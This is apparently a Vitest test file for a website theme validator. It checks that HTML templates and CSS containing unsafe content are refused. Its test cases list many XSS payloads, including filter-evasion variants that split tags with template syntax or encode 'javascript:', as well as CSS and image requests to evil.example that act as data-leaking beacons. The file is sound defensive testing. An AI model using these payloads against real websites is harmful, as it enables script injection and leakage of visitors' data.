import { describe, expect, it } from "vitest";
import { cssIssues } from "./internal/theme-css.js";
import { checkTheme } from "./theme-checks.js";
import { MAX_PART_USES, parseTemplate, renderTemplate } from "./theme-engine.js";

const OK = {
  "layout.html": '<header><a href="{{site.url}}">{{site.name}}</a></header><main>{{>body}}</main>',
  "page.html": "<h1>{{page.title}}</h1>{{#page.sections}}{{>section-hero}}{{/page.sections}}",
  "section-hero.html": '<section class="hero {{kind}}"><h2>{{heading}}</h2>{{textHtml}}</section>',
  "post.html": "<article><h1>{{post.title}}</h1>{{post.bodyHtml}}</article>",
  "category.html": "<h1>{{category.name}}</h1>",
  "search.html": "{{>pw.search}}",
  "not-found.html": "<p>{{words.notFound}}</p>",
  "theme.css": "body{background:url(/media/2026/12/a.webp)}@font-face{src:url('/fonts/x.woff2')}",
};
const errors = (files: Record<string, string>, kinds: string[] = []) =>
  checkTheme({ ...OK, ...files }, kinds).filter((i) => i.level === "error");
const messages = (files: Record<string, string>) => errors(files).map((i) => `${i.file}: ${i.message}`);

describe("checkTheme", () => {
  it("passes a whole, safe theme", () => {
    expect(checkTheme(OK, ["hero"])).toEqual([]);
  });

  it("names every missing file", () => {
    const { "post.html": _p, "theme.css": _c, ...rest } = OK;
    expect(checkTheme(rest).map((i) => i.file)).toEqual(["post.html", "theme.css"]);
  });

  it("refuses a template that does not parse, with its position", () => {
    expect(errors({ "page.html": "<h1>{{#page}}" })).toEqual([
      expect.objectContaining({ file: "page.html", at: 4 }),
    ]);
  });

  it.each([
    ["<script>alert(1)</script>", "<script>"],
    ["<SCRIPT src=x></SCRIPT>", "<script>"],
    ["<iframe src=/x></iframe>", "<iframe>"],
    ['<form action="/x"></form>', "pw.contactForm"],
    ['<link rel="stylesheet" href="https://x.test/a.css">', "<link>"],
    ["<style>body{}</style>", "<style>"],
    ['<meta http-equiv="refresh" content="0;url=https://x.test">', "<meta>"],
    ["<base href=https://x.test/>", "<base>"],
    ['<img src="/media/a.webp" onerror="alert(1)">', "onerror"],
    ['<a href="javascript:alert(1)">x</a>', "a link to the site"],
    ['<a href=" data:text/html,x">x</a>', "a link to the site"],
    ['<iframe srcdoc="<b>">', "<iframe>"],
  ])("refuses %s", (html, part) => {
    expect(messages({ "page.html": html }).join("\n")).toContain(part);
  });

  // Each one passed an earlier, pattern-based check.
  it.each([
    "<scr{{!x}}ipt>alert(1)</scr{{!x}}ipt>",
    "<img src=x o{{#zz}}{{/zz}}nerror=alert(1)>",
    "<scr{{>pw.search}}ipt>",
    '<me{{!}}ta http-equiv=refresh content="0;url=https://evil.example">',
    "<svg/onload=alert(1)>",
    '<img src="/media/x"onerror=alert(1)>',
    '<img src=x alt=">" onerror=alert(1)>',
    '<a href="&#106;avascript:alert(1)">x</a>',
    '<a href="java&Tab;script:alert(1)">x</a>',
    '<svg><a><animate attributeName="href" values="javascript:alert(1)"/></a></svg>',
    '<svg><set to="javascript:alert(1)"/></svg>',
    '<a title=">" href={{url}}>x</a>',
    '<a title=">" href="{{bodyHtml}}">x</a>',
    '<div style="background:url(https://evil.example/?{{title}})">',
    '<img src="https://evil.example/p.gif">',
    '<a href="{{title}}">x</a>',
    '<a href=" {{title}}">x</a>',
    '<a href="{{#x}}/x{{/x}}javascript:alert(1)">x</a>',
    '<div fill="url(https://evil.example/#a)">',
    "<!-- -{{!}}-> <img src=x onerror=1> -->",
    "<!-- --!> <img src=x onerror=1> -->",
    "x <",
    "<{{tag}}>",
    "<a {{attr}}>x</a>",
    '<p class="a {{#x}}" b="{{/x}}">',
    '<p title="{{> pw.search}}">',
    '<a href="/a" title="not closed>x</a>',
    // Found by a second security review.
    '<a href="{{nope.url}}javascript:alert(1)">x</a>',
    '<a href="{{nope.url}}{{title}}">x</a>',
    '<img src="{{nope.src}}https://evil.example/p.gif">',
    '<img srcset="/media/a.jpg 1x, https://evil.example/x.jpg 2x{{x}}">',
    '<img srcset="{{a.srcset}}, https://evil.example/x.jpg 2x">',
    '<a title=\u00a0" onclick=alert(1) x=">x</a>',
    '<a href=\u00a0"javascript:alert(1)">x</a>',
    '<div style="background:&#117;rl(https://evil.example/t.gif)">',
    '<svg><rect mask="&#117;rl(https://evil.example/m.svg#a)"></rect></svg>',
    '<a href="/" ping="https://evil.example/p">x</a>',
    '<img src="/media/a.jpg" attributionsrc="https://evil.example/a">',
    '<img src="{{cta.url}}">',
    '<img src="/media/../api/x">',
  ])("refuses %s", (html) => {
    expect(messages({ "page.html": html })).not.toEqual([]);
  });

  it("allows escaped fields in quoted values, link fields and a toggled class", () => {
    const html =
      '<a href="{{url}}" class="b {{#on}}on{{/on}}" title=\'{{t}}\'>{{label}}</a><img src="{{photo.src}}" alt="{{alt}}">' +
      '<a href="/tag/{{slug}}?p=1&amp;q=2">x</a><img srcset="/media/a.webp 1x, /media/b.webp 2x"><a href="#top">↑</a>' +
      '<p data-n="{{n}}" aria-label="a &quot;b&quot;" title="x"><svg viewBox="0 0 2 2"><path d="M0 0h2"></path></svg>';
    expect(errors({ "page.html": html })).toEqual([]);
  });

  it("refuses a part that names no file, and knows the platform parts", () => {
    expect(messages({ "page.html": "{{>missing}}{{>pw.languages}}{{>pw.nothing}}" })).toEqual([
      "page.html: {{>missing}} names no file: add missing.html",
      "page.html: {{>pw.nothing}} names no file: not a platform part",
    ]);
  });

  it("notes a section kind of the site without its template", () => {
    expect(checkTheme(OK, ["hero", "faq"])).toEqual([
      expect.objectContaining({ file: "section-faq.html", level: "note" }),
    ]);
  });
});

describe("cssIssues", () => {
  it.each([
    "@import url(/fonts/a.css);",
    "a{background:url(https://x.test/a.png)}",
    "a{background:url(//x.test/a.png)}",
    "a{width:expression(alert(1))}",
    "a{background:url(javascript:alert(1))}",
    "a{}</style><script>",
    "a{-moz-binding:url(/x.xml)}",
    '@\\69mport "https://evil.example/x.css";',
    'a{background:url("https://evil.example/x.png?\'")}',
    "a{background:u\\72l(https://evil.example/x)}",
    'a{background:image-set("https://evil.example/x.png" 1x)}',
    'a{background:-webkit-image-set("https://evil.example/x.png" 1x)}',
    'a{background:src("https://evil.example/x")}',
    "a{background:url(/fonts/../api/x)}",
  ])("refuses %s", (css) => {
    expect(cssIssues(css)).not.toEqual([]);
  });

  it("allows the site's own photos, fonts and inline images", () => {
    expect(
      cssIssues('a{background:url(data:image/svg+xml;base64,AA==)} b{background:url("/media/x.webp")}'),
    ).toEqual([]);
  });
});

describe("renderTemplate", () => {
  it("stops parts that use each other too often", () => {
    // p0 uses p1 twenty times, p1 uses p2 twenty times, …: 20^6 uses, only 6 deep.
    const parts = Object.fromEntries(
      Array.from({ length: 7 }, (_, i) => [
        `p${i}`,
        parseTemplate(i < 6 ? `{{>p${i + 1}}}`.repeat(20) : "x"),
      ]),
    );
    expect(() => renderTemplate(parseTemplate("{{>p0}}"), {}, parts)).toThrow(
      `more than ${MAX_PART_USES} times`,
    );
  });
});
